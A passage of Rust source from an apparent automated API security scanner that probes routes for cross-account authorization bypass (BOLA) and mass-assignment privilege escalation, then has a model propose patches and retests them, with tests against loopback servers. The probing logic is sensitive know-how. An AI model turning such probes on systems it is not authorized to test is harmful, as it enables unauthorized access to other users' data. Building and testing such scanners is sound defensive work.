        probes.push(probe_summary);
        if let Some(confirmed) = maybe_finding {
            for u in extract_uuids_from_str(&confirmed.response) {
                if !harvested.uuids.contains(&u) {
                    harvested.uuids.push(u);
                }
            }
            append_trajectory(
                &canonical_root,
                "exploit_verified",
                &confirmed,
                Some(200),
                Some(200),
                None,
            )?;
            findings.push(confirmed);
        }
    }

    let mut primary_finding_path = None;
    let mut findings_list_path = None;
    let mut regression_scripts = Vec::new();
    if let Some(first_finding) = findings.first() {
        primary_finding_path = Some(save_finding(&canonical_root, first_finding)?);
        findings_list_path = Some(save_findings_list(&canonical_root, &findings)?);
        for finding in &findings {
            if let Ok(script_path) = write_regression_script(&canonical_root, finding) {
                regression_scripts.push(script_path);
            }
        }
    }

    let exposed_count = findings.len();
    let summary = if exposed_count > 0 {
        format!(
            "Confirmed {} cross-account exposure(s) across {} probed route(s)",
            exposed_count,
            probes.len()
        )
    } else {
        format!(
            "All {} probed route(s) blocked unauthorized cross-account access",
            probes.len()
        )
    };

    Ok(AttackOutcome {
        exposed: exposed_count > 0,
        routes_discovered,
        routes_probed: probes.len(),
        exposed_count,
        primary_finding_path,
        findings_list_path,
        model_note,
        probes,
        findings,
        summary,
        regression_scripts,
    })
}

fn extract_json_object(raw: &str) -> Result<&str> {
    let start = raw
        .find('{')
        .context("Model output did not contain a JSON object")?;
    let end = raw
        .rfind('}')
        .context("Model output did not contain a closing '}'")?;
    ensure!(end > start, "Malformed JSON object in model output");
    Ok(&raw[start..=end])
}

fn build_fix_user_prompt(finding: &Finding, prior_feedback: &str, window: &str) -> String {
    let redacted_request = redact_wire_credentials(&finding.request);
    let redacted_response = redact_wire_credentials(&finding.response);
    format!(
        "Finding: {}\nFile: {} (around line {})\n{}\nCaptured unauthorized request:\n{}\nCaptured unauthorized response:\n{}\n\nFile window:\n{}",
        finding.title,
        finding.source,
        finding.line,
        prior_feedback,
        redacted_request,
        redacted_response,
        window
    )
}

pub fn run_fix(
    root: &Path,
    credentials: &Credentials,
    model: &str,
    apply: bool,
    verify: bool,
    reload_cmd: Option<&str>,
    max_attempts: usize,
) -> Result<FixOutcome> {
    let attempts_cap = max_attempts.clamp(1, 5);
    let recorded = load_finding(root)?;
    let source_path = validate_source(&recorded.root, &recorded.finding.source)?;
    let original_source =
        fs::read_to_string(&source_path).context("Cannot read vulnerable source file")?;

    let lines: Vec<&str> = original_source.lines().collect();
    let focus_line = recorded.finding.line as usize;
    let start_idx = focus_line.saturating_sub(35);
    let end_idx = (focus_line + 35).min(lines.len());
    let window = lines[start_idx..end_idx].join("\n");

    let system_prompt = "You are August Cyber's automated remediation engine. Return ONLY valid JSON with keys \"old_code\", \"new_code\", and \"explanation\". \"old_code\" must match an exact unique substring from the provided file window so replacing it enforces object ownership (returning 403 Forbidden to unauthorized actors while preserving 200 OK for the legitimate owner). Do not wrap in markdown fences.";

    let mut prior_feedback = String::new();
    let mut backup_path = None;

    for attempt in 1..=attempts_cap {
        let user_prompt = build_fix_user_prompt(&recorded.finding, &prior_feedback, &window);

        let raw_reply =
            call_cybercart_completion(credentials, model, system_prompt, &user_prompt, 1200)?;
        let json_slice = extract_json_object(&raw_reply)?;
        let proposal: ModelPatchProposal = serde_json::from_str(json_slice)
            .context("Model reply did not match {old_code, new_code, explanation} JSON schema")?;

        if proposal.old_code.is_empty() || proposal.old_code == proposal.new_code {
            prior_feedback = "Previous attempt returned an empty or identical replacement.".into();
            continue;
        }
        let occurrences = original_source.matches(&proposal.old_code).count();
        if occurrences != 1 {
            prior_feedback = format!(
                "Previous attempt old_code matched {occurrences} times; it must match exactly 1 unique block."
            );
            continue;
        }

        let patched_source = original_source.replacen(&proposal.old_code, &proposal.new_code, 1);
        let mut patch_hasher = Sha256::new();
        patch_hasher.update(proposal.old_code.as_bytes());
        patch_hasher.update(b"\n->\n");
        patch_hasher.update(proposal.new_code.as_bytes());
        let patch_sha256 = hex::encode(patch_hasher.finalize());

        if !apply {
            return Ok(FixOutcome {
                applied: false,
                attempts_used: attempt,
                source_file: recorded.finding.source,
                explanation: proposal.explanation,
                old_code: proposal.old_code,
                new_code: proposal.new_code,
                patch_sha256,
                backup_path: None,
                retest: None,
            });
        }

        if backup_path.is_none() {
            let august_dir = ensure_safe_august_dir(&recorded.root)?;
            let backups_dir = august_dir.join("backups");
            fs::create_dir_all(&backups_dir).context("Cannot create .august-cyber/backups")?;
            let bak_file = backups_dir.join(format!("{}.bak", &patch_sha256[..16]));
            fs::write(&bak_file, &original_source).context("Cannot save pre-patch backup")?;
            backup_path = Some(bak_file);
        }

        fs::write(&source_path, &patched_source).context("Cannot write patched source file")?;

        if let Some(cmd) = reload_cmd {
            let status = Command::new("sh")
                .args(["-c", cmd])
                .current_dir(&recorded.root)
                .status()
                .context("Failed executing --reload-cmd")?;
            if !status.success() {
                fs::write(&source_path, &original_source)
                    .context("Cannot restore original source after reload failure")?;
                prior_feedback =
                    "Previous patch failed to compile or reload via --reload-cmd.".into();
                continue;
            }
        }

        if !verify {
            return Ok(FixOutcome {
                applied: true,
                attempts_used: attempt,
                source_file: recorded.finding.source,
                explanation: proposal.explanation,
                old_code: proposal.old_code,
                new_code: proposal.new_code,
                patch_sha256,
                backup_path,
                retest: None,
            });
        }

        let retest_result = replay_finding(&recorded.finding)?;
        if retest_result.verdict == RetestVerdict::Blocked {
            append_trajectory(
                &recorded.root,
                "patch_and_retest_verified",
                &recorded.finding,
                retest_result.cross_user_status,
                retest_result.owner_status,
                Some(patch_sha256.clone()),
            )?;
            return Ok(FixOutcome {
                applied: true,
                attempts_used: attempt,
                source_file: recorded.finding.source,
                explanation: proposal.explanation,
                old_code: proposal.old_code,
                new_code: proposal.new_code,
                patch_sha256,
                backup_path,
                retest: Some(retest_result),
            });
        }

        // Roll back failed candidate patch before retrying or exiting.
        fs::write(&source_path, &original_source)
            .context("Cannot restore original source after unverified retest")?;
        prior_feedback = format!(
            "Previous patch failed live retest ({}: cross-user={:?}, owner={:?}). Enforce 403 for non-owners while keeping 200 for the owner.",
            retest_result.summary, retest_result.cross_user_status, retest_result.owner_status
        );
    }

    bail!(
        "Exhausted {attempts_cap} patch attempt(s) without passing 403/200 retest; original {} has been restored untouched",
        recorded.finding.source
    )
}

#[allow(clippy::too_many_arguments)]
pub fn run_sandbox_attack(
    root: &Path,
    remote_origin: &str,
    explicit_path: Option<&str>,
    actor_a_header: &str,
    actor_b_header: &str,
    sample_id: &str,
    changed_since: Option<&str>,
    max_routes: usize,
    credentials: &Credentials,
) -> Result<AttackOutcome> {
    let parsed_url = url::Url::parse(remote_origin.trim()).context("Invalid --sandbox staging URL")?;
    ensure!(
        parsed_url.scheme() == "https",
        "--sandbox remote target must use https://"
    );
    let domain = parsed_url
        .host_str()
        .context("--sandbox URL requires a domain host")?
        .to_string();
    let clean_origin = parsed_url.origin().ascii_serialization();

    let canonical_root = root.canonicalize().context("Cannot resolve project root")?;
    let candidates: Vec<DiscoveredRoute> = if let Some(route_path) = explicit_path {
        let (source_rel, source_line) = parse_source_arg(&canonical_root, None, route_path)?;
        vec![DiscoveredRoute {
            method: "GET".to_string(),
            pattern: route_path.to_string(),
            probe_path: route_path.to_string(),
            framework: "explicit",
            source: source_rel,
            line: source_line,
            has_param: true,
            has_auth_hint: false,
            sibling_rbac_outlier: false,
        }]
    } else {
        let changed_filter = match changed_since {
            Some(base_ref) => Some(changed_files_since(&canonical_root, base_ref)?),
            None => None,
        };
        discover_surface(&canonical_root, sample_id, changed_filter.as_ref())?
            .routes
            .into_iter()
            .filter(|r| r.method == "GET")
            .take(max_routes.max(1))
            .collect()
    };

    if candidates.is_empty() {
        return Ok(AttackOutcome {
            exposed: false,
            routes_discovered: 0,
            routes_probed: 0,
            exposed_count: 0,
            primary_finding_path: None,
            findings_list_path: None,
            model_note: None,
            probes: Vec::new(),
            findings: Vec::new(),
            summary: "No matching GET routes discovered for remote sandbox probe.".to_string(),
            regression_scripts: Vec::new(),
        });
    }

    let sbx = create_sandbox(credentials, &domain, "small", 600, Some("august-cli-attack"))?;
    let mut probes = Vec::new();
    let mut findings = Vec::new();

    let actor_a_id = extract_actor_identifier(actor_a_header);
    let owner_b_id = extract_actor_identifier(actor_b_header);

    let probe_run = (|| -> Result<()> {
        for candidate in &candidates {
            let (owner_status, owner_raw) = probe_https_via_sandbox(
                credentials,
                &sbx.id,
                &clean_origin,
                &candidate.probe_path,
                Some(actor_b_header),
            )?;
            let (cross_status, cross_raw) = probe_https_via_sandbox(
                credentials,
                &sbx.id,
                &clean_origin,
                &candidate.probe_path,
                Some(actor_a_header),
            )?;

            let owner_body = http_body(&owner_raw).trim();
            let cross_body = http_body(&cross_raw).trim();
            let victim_leak = owner_status == Some(200)
                && cross_status == Some(200)
                && candidate.has_param
                && is_verified_bola_victim_leak(
                    &candidate.pattern,
                    &candidate.probe_path,
                    owner_body,
                    cross_body,
                    actor_a_id.as_deref(),
                    owner_b_id.as_deref(),
                );

            if victim_leak {
                let finding = Finding {
                    title: format!(
                        "Cross-account authorization bypass on GET {}{}",
                        clean_origin, candidate.probe_path
                    ),
                    request: format!("GET {} HTTP/1.1\r\nHost: {}\r\n{}\r\n\r\n", candidate.probe_path, domain, actor_a_header),
                    response: if cross_raw.is_empty() {
                        "HTTP/1.1 200 OK\r\n\r\n{}".to_string()
                    } else {
                        cross_raw
                    },
                    source: candidate.source.clone(),
                    line: candidate.line,
                    severity: Some("high".to_string()),
                    category: Some("bola".to_string()),
                    evidence_refs: Vec::new(),
                    chain_setup: Vec::new(),
                    retest: None,
                };
                append_trajectory(
                    &canonical_root,
                    "sandbox_exploit_verified",
                    &finding,
                    cross_status,
                    owner_status,
                    None,
                )?;
                probes.push(RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: candidate.probe_path.clone(),
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict: "exposed",
                    oracle: "bola",
                });
                findings.push(finding);
            } else {
                let verdict = if owner_status == Some(200) && cross_status == Some(200) {
                    "user_scoped_200"
                } else if matches!(cross_status, Some(401 | 403 | 404)) && owner_status == Some(200) {
                    "blocked"
                } else {
                    "not_reproduced"
                };
                probes.push(RouteProbeSummary {
                    method: candidate.method.clone(),
                    path: candidate.probe_path.clone(),
                    source: candidate.source.clone(),
                    line: candidate.line,
                    cross_user_status: cross_status,
                    owner_status,
                    verdict,
                    oracle: "bola",
                });
            }
        }
        Ok(())
    })();

    // Always stop the cloud sandbox so per-second metering halts cleanly.
    if let Err(stop_err) = stop_sandbox(credentials, &sbx.id) {
        eprintln!("august: warning: could not stop sandbox {}: {stop_err:#}", sbx.id);
    }
    probe_run?;

    let mut primary_finding_path = None;
    let mut findings_list_path = None;
    if let Some(first) = findings.first() {
        primary_finding_path = Some(save_finding(&canonical_root, first)?);
        findings_list_path = Some(save_findings_list(&canonical_root, &findings)?);
    }

    let exposed_count = findings.len();
    let probed_count = probes.len();
    Ok(AttackOutcome {
        exposed: exposed_count > 0,
        routes_discovered: candidates.len(),
        routes_probed: probed_count,
        exposed_count,
        primary_finding_path,
        findings_list_path,
        model_note: Some(format!("Executed inside scope-locked August Sandbox {}", sbx.id)),
        probes,
        findings,
        summary: if exposed_count > 0 {
            format!(
                "Confirmed {} exposure(s) on {} via Sandbox {}",
                exposed_count, domain, sbx.id
            )
        } else {
            format!(
                "All {} route(s) blocked unauthorized access on {} (Sandbox {})",
                probed_count,
                domain,
                sbx.id
            )
        },
        regression_scripts: Vec::new(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::{Read as _, Write as _};
    use std::net::TcpListener;

    #[test]
    fn fix_prompt_redacts_all_canary_credentials_while_keeping_http_and_code_context() {
        let canary_bearer = "CANARY_BEARER_SECRET_999";
        let canary_cookie = "CANARY_COOKIE_SECRET_888";
        let canary_api_key = "CANARY_API_KEY_777";
        let finding = Finding {
            title: "Cross-account BOLA on GET /api/invoices/99".to_string(),
            request: format!(
                "GET /api/invoices/99 HTTP/1.1\r\nHost: 127.0.0.1:8000\r\nAuthorization: Bearer {canary_bearer}\r\nCookie: sid={canary_cookie}\r\nX-API-Key: {canary_api_key}\r\nAccept: application/json\r\nConnection: close\r\n\r\n"
            ),
            response: format!(
                "HTTP/1.1 200 OK\r\nSet-Cookie: sid={canary_cookie}\r\nContent-Type: application/json\r\n\r\n{{\"invoice_id\":99,\"owner\":\"bob\",\"password\":\"{canary_bearer}\",\"api_key\":\"{canary_api_key}\"}}"
            ),
            source: "src/invoices.ts".to_string(),
            line: 14,
            severity: Some("high".to_string()),
            category: Some("bola".to_string()),
            evidence_refs: Vec::new(),
            retest: None,
            chain_setup: Vec::new(),
        };

        let prompt = build_fix_user_prompt(
            &finding,
            "",
            "app.get('/api/invoices/:id', (req, res) => db.getInvoice(req.params.id));",
        );

        assert!(!prompt.contains(canary_bearer), "Bearer canary leaked in fix prompt:\n{prompt}");
        assert!(!prompt.contains(canary_cookie), "Cookie canary leaked in fix prompt:\n{prompt}");
        assert!(!prompt.contains(canary_api_key), "API key canary leaked in fix prompt:\n{prompt}");
        assert!(prompt.contains("GET /api/invoices/99 HTTP/1.1"));
        assert!(prompt.contains("HTTP/1.1 200 OK"));
        assert!(prompt.contains("Authorization: [REDACTED]"));
        assert!(prompt.contains("Cookie: [REDACTED]"));
        assert!(prompt.contains("X-API-Key: [REDACTED]"));
        assert!(prompt.contains("Set-Cookie: [REDACTED]"));
        assert!(prompt.contains("Accept: application/json"));
        assert!(prompt.contains("\"invoice_id\":99"));
        assert!(prompt.contains("\"owner\":\"bob\""));
        assert!(prompt.contains("\"password\":\"[REDACTED]\""));
        assert!(prompt.contains("\"api_key\":\"[REDACTED]\""));
    }

    #[test]
    fn verified_rollback_detects_non_2xx_and_transport_errors_and_mass_assignment_records_cleanup_failed() -> Result<()> {
        // 1. Direct rollback check: 200 OK passes, 500 Internal Server Error flags cleanup_failed, closed port flags cleanup_failed
        let listener = TcpListener::bind(("127.0.0.1", 0))?;
        let addr = listener.local_addr()?;
        let server = std::thread::spawn(move || -> Result<()> {
            for turn in 0..2 {
                let (mut stream, _) = listener.accept()?;
                let mut buf = Vec::new();
                while !buf.ends_with(b"\r\n\r\n") {
                    let mut byte = [0_u8; 1];
                    stream.read_exact(&mut byte)?;
                    buf.push(byte[0]);
                }
                let head = String::from_utf8_lossy(&buf);
                let len = head
                    .lines()
                    .find_map(|l| {
                        let (k, v) = l.split_once(':')?;
                        k.eq_ignore_ascii_case("content-length")
                            .then(|| v.trim().parse::<usize>().ok())?
                    })
                    .unwrap_or(0);
                let mut body = vec![0_u8; len];
                stream.read_exact(&mut body)?;
                let resp = if turn == 0 {
                    "HTTP/1.1 200 OK\r\nContent-Length: 11\r\nConnection: close\r\n\r\n{\"ok\":true}"
                } else {
                    "HTTP/1.1 500 Internal Server Error\r\nContent-Length: 4\r\nConnection: close\r\n\r\nfail"
                };
                stream.write_all(resp.as_bytes())?;
            }
            Ok(())
        });

        let ok_rb = execute_verified_rollback(
            addr,
            "PATCH",
            "/api/profile/alice",
            Some("X-User-Id: alice"),
            Some(r#"{"role":"member","is_admin":false,"isAdmin":false}"#),
            "test ok",
        );
        assert!(!ok_rb.cleanup_failed);
        assert_eq!(ok_rb.status, Some(200));
        assert!(ok_rb.warning.is_none());

        let fail_rb = execute_verified_rollback(
            addr,
            "PATCH",
            "/api/profile/alice",
            Some("X-User-Id: alice"),
            Some(r#"{"role":"member","is_admin":false,"isAdmin":false}"#),
            "test 500",
        );
        server.join().expect("server thread panicked")?;
        assert!(fail_rb.cleanup_failed);
        assert_eq!(fail_rb.status, Some(500));
        assert!(
            fail_rb
                .warning
                .as_deref()
                .is_some_and(|w| w.contains("cleanup_failed"))
        );

        let dead_listener = TcpListener::bind(("127.0.0.1", 0))?;
        let dead_addr = dead_listener.local_addr()?;
        drop(dead_listener);
        let err_rb = execute_verified_rollback(
            dead_addr,
            "PATCH",
            "/api/profile/alice",
            Some("X-User-Id: alice"),
            Some(r#"{"role":"member"}"#),
            "test unreachable",
        );
        assert!(err_rb.cleanup_failed);
        assert_eq!(err_rb.status, None);
        assert!(
            err_rb
                .warning
                .as_deref()
                .is_some_and(|w| w.contains("cleanup_failed"))
        );

        // 2. End-to-end mass assignment oracle: reads baseline fields, escalates, and records cleanup_failed when rollback fails
        let ma_listener = TcpListener::bind(("127.0.0.1", 0))?;
        let ma_addr = ma_listener.local_addr()?;
        let ma_server = std::thread::spawn(move || -> Result<String> {
            let mut captured_rollback_body = String::new();
            for turn in 0..3 {
                let (mut stream, _) = ma_listener.accept()?;
                let mut buf = Vec::new();
                while !buf.ends_with(b"\r\n\r\n") {
                    let mut byte = [0_u8; 1];
                    stream.read_exact(&mut byte)?;
                    buf.push(byte[0]);
                }
                let head = String::from_utf8_lossy(&buf);
                let len = head
                    .lines()
                    .find_map(|l| {
                        let (k, v) = l.split_once(':')?;
                        k.eq_ignore_ascii_case("content-length")
                            .then(|| v.trim().parse::<usize>().ok())?
                    })
                    .unwrap_or(0);
                let mut body = vec![0_u8; len];
                stream.read_exact(&mut body)?;
                let body_str = String::from_utf8_lossy(&body).to_string();
                let resp = match turn {
                    0 => "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 52\r\nConnection: close\r\n\r\n{\"role\":\"analyst\",\"is_admin\":false,\"isAdmin\":false}",
                    1 => "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: 48\r\nConnection: close\r\n\r\n{\"role\":\"admin\",\"is_admin\":true,\"isAdmin\":true}",
                    _ => {
                        captured_rollback_body = body_str;
                        "HTTP/1.1 500 Internal Server Error\r\nContent-Length: 14\r\nConnection: close\r\n\r\nrollback error"
                    }
                };
                stream.write_all(resp.as_bytes())?;
            }
            Ok(captured_rollback_body)
        });

        let candidate = DiscoveredRoute {
            method: "PATCH".to_string(),
            pattern: "/api/users/:id".to_string(),
            probe_path: "/api/users/alice".to_string(),
            framework: "express",
            source: "app.py".to_string(),
            line: 10,
            has_param: true,
            has_auth_hint: true,
            sibling_rbac_outlier: false,
        };
        let res = try_mass_assignment_oracle(ma_addr, &candidate, "X-User-Id: alice", None)?;
        let rollback_body = ma_server.join().expect("ma server panicked")?;
        let parsed_rb: serde_json::Value = serde_json::from_str(&rollback_body)?;
        assert_eq!(parsed_rb["role"], "analyst");
        assert_eq!(parsed_rb["is_admin"], false);
        assert_eq!(parsed_rb["isAdmin"], false);

        let (_, finding) = res.expect("mass assignment finding should be returned");
        assert!(
            finding
                .evidence_refs
                .iter()
                .any(|e| e.note.contains("cleanup_failed")),
            "Failed rollback must be recorded as cleanup_failed warning in evidence_refs"
        );

        // 3. Baseline rollback payload preserves true boolean values rather than hardcoding false
        let preserved = build_mass_assignment_rollback_payload("editor", Some(true), Some(false));
        let parsed_preserved: serde_json::Value = serde_json::from_str(&preserved)?;
        assert_eq!(parsed_preserved["role"], "editor");
        assert_eq!(parsed_preserved["is_admin"], true);
        assert_eq!(parsed_preserved["isAdmin"], false);

        Ok(())
    }

    #[test]
    fn user_scoped_routes_do_not_false_positive_bola_and_delete_routes_do_not_crash() -> Result<()> {
        use std::thread;
        use std::time::Duration;
        // 1. Unit check: trailing static path word ("goals") must NOT count as a victim leak
        // when Alice gets Alice's own goals and Bob gets Bob's own goals.
        assert!(!is_verified_bola_victim_leak(
            "/api/users/:id/goals",
            "/api/users/2002/goals",
            r#"{"user":"bob","goals":["ship v1"]}"#,
            r#"{"user":"alice","goals":["run 5k"]}"#,
            Some("alice"),
            Some("bob"),
        ));
        // Empty identical JSON across both users must NOT false-positive as BOLA.
        assert!(!is_verified_bola_victim_leak(
            "/api/users/:id/goals",
            "/api/users/2002/goals",
            r#"{"goals":[]}"#,
            r#"{"goals":[]}"#,
            Some("alice"),
            Some("bob"),
        ));
        // Real victim leak (Alice receives Bob's invoice data) MUST still be caught!
        assert!(is_verified_bola_victim_leak(
            "/api/invoices/:id",
            "/api/invoices/2002",
            r#"{"id":"2002","owner":"bob","amount":9900}"#,
            r#"{"id":"2002","owner":"bob","amount":9900}"#,
            Some("alice"),
            Some("bob"),
        ));

        // 2. End-to-end loopback scan with GET user-scoped route + DELETE route + real BOLA route
        let temp_root = std::env::temp_dir().join(format!(
            "august-valentina-regress-{}",
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_nanos()
        ));
        fs::create_dir_all(&temp_root)?;
        fs::write(
            temp_root.join("app.js"),
            r#"
const express = require("express");
const app = express();
app.get("/api/users/:id/goals", (req, res) => res.json({}));
app.delete("/api/goals/:id", (req, res) => res.status(403).json({ error: "forbidden" }));
app.get("/api/invoices/:id", (req, res) => res.json({}));
"#,
        )?;

        let listener = TcpListener::bind("127.0.0.1:0")?;
        let addr = listener.local_addr()?;
        listener.set_nonblocking(false)?;

        let server = thread::spawn(move || -> Result<()> {
            // Serve up to 30 short loopback HTTP requests cleanly
            for _ in 0..30 {
                listener.set_nonblocking(false)?;
                let Ok((mut stream, _)) = listener.accept() else {
                    break;
                };
                stream.set_read_timeout(Some(Duration::from_millis(500)))?;
                let mut buf = [0u8; 4096];
                let n = stream.read(&mut buf).unwrap_or(0);
                if n == 0 {
                    continue;
                }
                let req = String::from_utf8_lossy(&buf[..n]);
                let first_line = req.lines().next().unwrap_or("");
                let mut parts = first_line.split_whitespace();
                let method = parts.next().unwrap_or("");
                let path = parts.next().unwrap_or("");
                let lower = req.to_ascii_lowercase();
                let is_alice = lower.contains("x-user: alice");
                let is_bob = lower.contains("x-user: bob");

                let (status, body) = if method == "GET" && path.contains("/goals") {
                    if is_alice {
                        ("200 OK", r#"{"owner":"alice","goals":["alice-only"]}"#)
                    } else if is_bob {
                        ("200 OK", r#"{"owner":"bob","goals":["bob-only"]}"#)
                    } else {
                        ("401 Unauthorized", r#"{"error":"auth required"}"#)
                    }
                } else if method == "DELETE" && path.contains("/goals/") {
                    if is_bob {
                        ("200 OK", r#"{"deleted":true}"#)
                    } else {
                        ("403 Forbidden", r#"{"error":"forbidden"}"#)
                    }
                } else if method == "GET" && path.contains("/invoices/") {
                    if is_alice || is_bob {
                        ("200 OK", r#"{"id":"2002","owner":"bob","total":4200}"#)
                    } else {
                        ("401 Unauthorized", r#"{"error":"auth required"}"#)
                    }
                } else {
                    ("404 Not Found", r#"{"error":"not found"}"#)
                };

                let resp = format!(
                    "HTTP/1.1 {status}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                    body.len()
                );
                let _ = stream.write_all(resp.as_bytes());
                let _ = stream.flush();
            }
            Ok(())
        });

        let outcome = run_attack(
            &temp_root,
            addr,
            None,
            "X-User: alice",
            "X-User: bob",
            None,
            None,
            "2002",
            None,
            10,
            None,
            true,
        )?;
        // Drop listener by connecting once if thread still waiting, ignore errors
        drop(server);

        assert!(
            !outcome.findings.iter().any(|f| f.request.contains("/goals")),
            "per-user /goals and DELETE /goals must NOT false-positive as BOLA: {:?}",
            outcome.findings
        );
        assert!(
            outcome.probes.iter().any(|p| p.method == "DELETE" && p.verdict == "blocked"),
            "DELETE route must probe cleanly without crashing on HTTP body rule: {:?}",
            outcome.probes
        );
        assert!(
            outcome
                .findings
                .iter()
                .any(|f| f.category.as_deref() == Some("bola") && f.request.contains("/invoices/")),
            "real cross-account BOLA on /invoices/:id must still be caught: {:?}",
            outcome.findings
        );

        let _ = fs::remove_dir_all(&temp_root);
        Ok(())
    }
}
